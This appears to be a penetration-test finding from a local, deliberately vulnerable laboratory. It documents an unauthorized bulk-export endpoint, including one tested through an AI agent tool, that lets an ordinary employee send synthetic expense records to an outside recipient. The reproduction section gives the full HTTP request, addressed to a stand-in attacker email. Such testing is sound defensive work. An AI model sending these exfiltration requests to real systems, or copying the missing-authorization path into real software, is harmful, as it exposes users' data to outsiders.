# AI-006 — Unauthorized Simulated Bulk Export

**Category:** Excessive agency / missing authorization / simulated data exfiltration  
**Provisional severity:** High in vulnerable mode (bulk cross-user data exposure within laboratory)  
**Status:** Confirmed vulnerable behavior; secure behavior confirmed; no real email transmitted

## Summary
An ordinary employee could invoke the deliberately vulnerable bulk-export endpoint and specify an unauthorized recipient. The application recorded all three synthetic employee expense records in its local `EmailOutbox`. Secure mode rejected the same attempted export.

## Affected components
`POST /labs/ai006/export`, `app/labs/vulnerable_export.py`, email policy and service code, and the local `EmailOutbox` model. An agent tool variant was also tested separately.

## Reproduction — local lab only
**Authenticated identity:** `employee_101`  
**Request:**
```http
POST /labs/ai006/export HTTP/1.1
Host: 127.0.0.1:8000
Authorization: Bearer <REDACTED_TEST_TOKEN>
Content-Type: application/json

{"recipient": "attacker@example.invalid"}
```

**Secure response observed:** HTTP `403`, `{"detail":"Bulk export denied by security policy"}`.  
**Vulnerable response observed:** HTTP `200`, with `"status":"SIMULATED_SENT"` and a new outbox identifier.

## Confirmed evidence and impact
The local outbox held a synthetic record addressed to `attacker@example.invalid`, with:
```text
expense_code,amount,status,owner_id
EXP-101,2500,Pending,1
EXP-205,6800,Approved,2
EXP-309,1200,Rejected,3
```
This demonstrates unauthorized **simulated bulk export**. It does **not** demonstrate an external email transmission or compromise of real user information.

## Root cause
The vulnerable path bypasses bulk-export authorization and recipient restrictions. The secure path checks authorization and permits only approved recipient behavior.

## Remediation and retest
Keep recipient and ownership enforcement in backend services, independently of any agent requests. Evidence includes Burp Repeater 403/200 comparisons and local outbox inspection. Relevant automated checks include `tests/test_email_policy.py` and `tests/test_ai006_agent_tool.py`.

## Limitations and recommendations
The endpoint is deliberately vulnerable and must remain local/disabled in production. Validate audit logs, privileged bulk-export approvals, recipient allowlists, and rate limits before any real email integration.

## Environment and evidence standard

- **Target:** AegisAI local laboratory (`127.0.0.1`); all employee, expense, and HR records are synthetic.
- **Evidence standard:** Results below distinguish observed behavior from hypothetical impact. Add sanitized request/response excerpts or screenshots only after checking for JWTs, credentials, and local identifying information.
- **Risk rating:** Provisional, scoped to the intentionally vulnerable laboratory; not a production CVSS assessment.
- **Reproduction limitation:** Do not expose deliberately vulnerable endpoints to the public internet.
